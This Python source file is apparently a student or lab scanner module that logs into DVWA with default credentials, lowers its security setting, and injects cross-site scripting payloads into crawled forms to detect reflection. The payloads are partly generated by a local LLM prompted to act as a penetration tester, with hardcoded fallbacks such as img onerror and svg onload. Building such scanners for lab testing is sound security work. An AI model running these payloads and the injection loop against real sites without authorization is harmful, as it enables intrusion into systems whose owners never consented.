"""WebScanPro - AI-Driven Cross-Site Scripting (XSS) Testing Module"""

import os
import sys
import json
import requests
from bs4 import BeautifulSoup
from urllib.parse import urljoin, urlparse
from openai import OpenAI
import dotenv

dotenv.load_dotenv()

OLLAMA_BASE_URL = os.getenv("OLLAMA_BASE_URL", "http://localhost:11434/v1")
OLLAMA_MODEL = os.getenv("OLLAMA_MODEL", "qwen3:1.7b")

client = OpenAI(base_url=OLLAMA_BASE_URL, api_key="ollama")

print(f"[*] Using Ollama model: {OLLAMA_MODEL} at {OLLAMA_BASE_URL}")

_CACHED_PAYLOADS = None


def generate_llm_xss_payloads(form_data):
    global _CACHED_PAYLOADS
    if _CACHED_PAYLOADS is not None:
        return _CACHED_PAYLOADS

    prompt = f"""
    You are an expert penetration tester. Generate 5 effective Cross-Site Scripting (XSS) payloads.
    Form details: {json.dumps(form_data)}
    Requirements:
    - Mix of script tags, attribute breakouts, and event handler injections.
    - Use 'WebScanPro_XSS' as the identifier in alert calls.
    - Respond ONLY with a valid JSON array of strings.
    - No markdown, no explanations, just the JSON array.
    - All strings must use double quotes and be properly escaped.
    Example: ["<script>alert('WebScanPro_XSS')</script>", "<img src=x onerror=alert('WebScanPro_XSS')>"]
    """
    try:
        response = client.chat.completions.create(
            model=OLLAMA_MODEL,
            messages=[{"role": "user", "content": prompt}]
        )
        text = response.choices[0].message.content.strip()
        if text.startswith("```json"): text = text[7:]
        if text.startswith("```"): text = text[3:]
        if text.endswith("```"): text = text[:-3]
        payloads = json.loads(text.strip())
        if isinstance(payloads, list) and len(payloads) > 0:
            _CACHED_PAYLOADS = payloads
            return payloads
        raise ValueError("Empty list")
    except Exception as e:
        print(f"[-] LLM failed: {e}. Using default payloads.")
        _CACHED_PAYLOADS = [
            "<script>alert('WebScanPro_XSS')</script>",
            "\"><img src=x onerror=alert('WebScanPro_XSS')>",
            "<svg/onload=alert('WebScanPro_XSS')>",
            "';alert('WebScanPro_XSS')//",
            "\"><svg onload=alert('WebScanPro_XSS')>"
        ]
        return _CACHED_PAYLOADS


def login_dvwa(base_url, login_url, username="admin", password="password"):
    session = requests.Session()
    try:
        login_page = session.get(login_url)
        soup = BeautifulSoup(login_page.text, 'html.parser')
        user_token = soup.find('input', {'name': 'user_token'})
        user_token_value = user_token['value'] if user_token else None

        login_data = {'username': username, 'password': password, 'Login': 'Login'}
        if user_token_value:
            login_data['user_token'] = user_token_value

        # FIX: allow_redirects=True so session is properly established
        session.post(login_url, data=login_data, allow_redirects=True)

        # Force security cookie
        if not session.cookies.get('security'):
            session.cookies.set('security', 'low')

        # Verify session actually works
        verify = session.get(base_url.rstrip('/') + '/index.php', allow_redirects=True)
        if is_session_expired(verify):
            print("[-] Login failed — session not established.")
            return None

        print("[+] Login successful.")
        print("[+] Security level forced to: low")
        return session
    except Exception as e:
        print(f"[-] Login error: {e}")
        return None


def is_session_expired(response):
    """Check if redirected to login page."""
    return response.url.rstrip('/').endswith('login.php')


def build_url(base_url, action):
    if not action:
        return base_url
    parsed = urlparse(action)
    if parsed.netloc:
        return base_url.rstrip('/') + '/' + parsed.path.lstrip('/')
    return urljoin(base_url.rstrip('/') + '/', action.lstrip('/'))


def test_form_xss(base_url, form, session, payloads):
    vulnerabilities = []

    action = form.get('action', '')
    url = build_url(base_url, action)
    method = form.get('method', 'get').lower()

    print(f"    [*] Resolved URL: {url}")

    for payload in payloads:
        for input_field in form.get('inputs', []):
            if input_field.get('type') in ['text', 'hidden', 'password', 'textarea']:
                name = input_field.get('name')
                if not name:
                    continue

                data = {}
                for inp in form.get('inputs', []):
                    inp_name = inp.get('name', '')
                    inp_type = inp.get('type', 'text')
                    if inp_name == name:
                        data[inp_name] = payload
                    elif inp_type == 'submit':
                        data[inp_name] = inp.get('value', 'Submit') or 'Submit'
                    else:
                        data[inp_name] = inp.get('value', '') or ''

                try:
                    if method == 'post':
                        response = session.post(url, data=data, allow_redirects=True)
                        test_url = url
                    else:
                        response = session.get(url, params=data, allow_redirects=True)
                        test_url = response.url

                    if is_session_expired(response):
                        print(f"    [-] Session expired (redirected to login).")
                        return vulnerabilities

                    print(f"    [->] {test_url}")
                    print(f"    [->] Input: '{name}' | Payload: {payload[:50]}...")

                    if payload in response.text:
                        print(f"    [!!] XSS FOUND: Input '{name}' reflected payload!")
                        vulnerabilities.append({
                            'url': url,
                            'form_action': test_url,
                            'method': method,
                            'vulnerable_input': name,
                            'payload': payload,
                            'error_detected': "Payload reflected in HTML response",
                            'remediation': (
                                "Use context-aware output encoding "
                                "(e.g., htmlspecialchars() in PHP) to sanitize "
                                "user input before rendering it in the browser."
                            )
                        })

                except requests.RequestException as e:
                    print(f"    [-] Request error: {e}")

    return vulnerabilities


def main():
    if len(sys.argv) < 3:
        print("Usage: python xss_tester.py <base_url> <login_url> [crawler_output]")
        sys.exit(1)

    base_url = sys.argv[1]
    login_url = sys.argv[2]
    crawler_output = sys.argv[3] if len(sys.argv) > 3 else 'result.json'

    session = login_dvwa(base_url, login_url)
    if not session:
        sys.exit(1)

    try:
        with open(crawler_output, 'r') as f:
            data = json.load(f)
    except FileNotFoundError:
        print(f"[-] File '{crawler_output}' not found.")
        sys.exit(1)

    all_vulnerabilities = []
    forms_to_test = data.get('forms', [])

    if not forms_to_test:
        print("[-] No forms found.")
        sys.exit(1)

    print("\n[+] Starting AI-Driven XSS Tests...")
    print("[*] Generating LLM payloads (once for all forms)...")
    payloads = generate_llm_xss_payloads(forms_to_test[0] if forms_to_test else {})
    print(f"[+] Using {len(payloads)} payloads for all forms.")

    for form in forms_to_test:
        action = form.get('action', '')
        if not action or 'vulnerabilities' not in action:
            continue

        print(f"\n[*] Testing form: {action}")
        vulns = test_form_xss(base_url, form, session, payloads)
        all_vulnerabilities.extend(vulns)

    os.makedirs('modules', exist_ok=True)
    with open('modules/xss_vulnerabilities.json', 'w') as f:
        json.dump(all_vulnerabilities, f, indent=4)

    print(f"\n[+] Done. Found {len(all_vulnerabilities)} vulnerabilities.")
    print("[+] Saved to modules/xss_vulnerabilities.json")


if __name__ == "__main__":
    main()